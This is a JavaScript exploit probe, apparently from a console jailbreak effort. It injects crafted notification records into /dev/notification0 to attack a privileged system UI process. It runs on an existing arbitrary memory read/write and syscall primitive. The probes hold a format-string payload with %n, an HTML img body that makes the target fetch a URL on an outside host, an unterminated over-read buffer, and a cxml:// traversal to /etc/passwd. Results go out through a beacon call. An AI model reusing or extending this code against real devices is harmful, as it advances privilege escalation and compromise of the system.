// probe444 — map SceShellUI's parsing of an injected notification body.
// probe442/443: uid 1 writes 0xc30 records to /dev/notification0; the privileged
// consumer drains them and displays the body ("GALB-SSRF-A" popped up). The
// icon URL was NOT fetched. This probe tests the body/fields one at a time:
//   1 HTML/img body -> does the renderer fetch a URL?
//   2 format string -> printf bug?
//   3 0xc30 all-'A' no NUL -> string over-read?
//   4 cxml:// path traversal icon
//   5 type=0/target=0 field matrix
// Watch the console for each popup and host.log for /notif444.
const SYS = { open: 5, write: 4, read: 3, nanosleep: 240 };
const O_RDWR_NB = 6;
const TESTS = [1, 2, 3, 4, 5];
let path = 0, rec = 0, rbuf = 0, ts = 0, fd = -1;
let res = [];
function putstr(addr, s, max) {
  for (let i = 0; i < max - 1 && i < s.length; i++) write8(addr + i, s.charCodeAt(i) & 0xff);
  write8(addr + Math.min(max - 1, s.length), 0);
}
function zeroRec() { for (let i = 0; i < 0xc30; i++) write8(rec + i, 0); }
function base(type, target, flags) {
  zeroRec();
  write32(rec + 0x00, type);
  write32(rec + 0x10, target >>> 0);
  write32(rec + 0x2c, flags >>> 0);
}
function buildTest(n) {
  if (n === 1) { base(0x64, 0xffffffff, 1); putstr(rec + 0x2d, 'GALB-HTML<img src="http://192.168.1.10/notif444a.png">', 0x400); putstr(rec + 0x42d, 'cxml://psnotification/tex_icon_system', 0x803); }
  else if (n === 2) { base(0x65, 0xffffffff, 1); putstr(rec + 0x2d, 'GALB-FMT-%p.%p.%n', 0x400); putstr(rec + 0x42d, 'cxml://psnotification/tex_icon_system', 0x803); }
  else if (n === 3) { for (let i = 0; i < 0xc30; i++) write8(rec + i, 0x41); write32(rec + 0x00, 0x64); write32(rec + 0x10, 0xffffffff); write32(rec + 0x2c, 1); }
  else if (n === 4) { base(0x65, 0xffffffff, 1); putstr(rec + 0x2d, 'GALB-TRAV', 0x400); putstr(rec + 0x42d, 'cxml://psnotification/../../../../etc/passwd', 0x803); }
  else { base(0, 0, 0); putstr(rec + 0x2d, 'GALB-TYPE0', 0x400); putstr(rec + 0x42d, 'cxml://psnotification/tex_icon_system', 0x803); }
}
function poc_prepare() {
  const s = '/dev/notification0'; path = malloc(32);
  for (let i = 0; i < s.length; i++) write8(path + i, s.charCodeAt(i)); write8(path + s.length, 0);
  rec = malloc(0xc30); rbuf = malloc(0x2000); ts = malloc(16);
  write64(ts, 2n); write64(ts + 8, 0n);
  globalThis.POC_ROUNDS = 7;
  globalThis.PROBE_OUTPUTS = [];
}
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  if (R === 0) return [
    { rax: SYS.open, address: t.syscall_wrapper, args: [path, O_RDWR_NB], tag: 'open' },
    { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R >= 1 && R <= 5) {
    buildTest(TESTS[R - 1]);
    return [
      { rax: SYS.write, address: t.syscall_wrapper, args: [fd, rec, 0xc30], tag: 'w' + R },
      { rax: SYS.nanosleep, address: t.syscall_wrapper, args: [ts, 0], tag: 's' + R },
      { rax: SYS.read, address: t.syscall_wrapper, args: [fd, rbuf, 0x2000], tag: 'r' + R },
      { address: t.errno_fn, args: [], tag: 'errno' }];
  }
  return [{ address: t.errno_fn, args: [], tag: 'errno' }];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  const n = (x) => (x === null || x === undefined ? -2 : Number(BigInt.asIntN(64, x)));
  if (R === 0) { fd = n(v[1]); return false; }
  if (R >= 1 && R <= 5) {
    const w = n(v[1]), rd = n(v[3]);
    res[R - 1] = `${TESTS[R - 1]}:${w}/${rd}`;
    beacon('P444T' + TESTS[R - 1], `w=${w}|read=${rd}`);
    return false;
  }
  beacon('P444', `fd=${fd}|` + res.join('|'));
  return false;
}
function poc_finish() {}
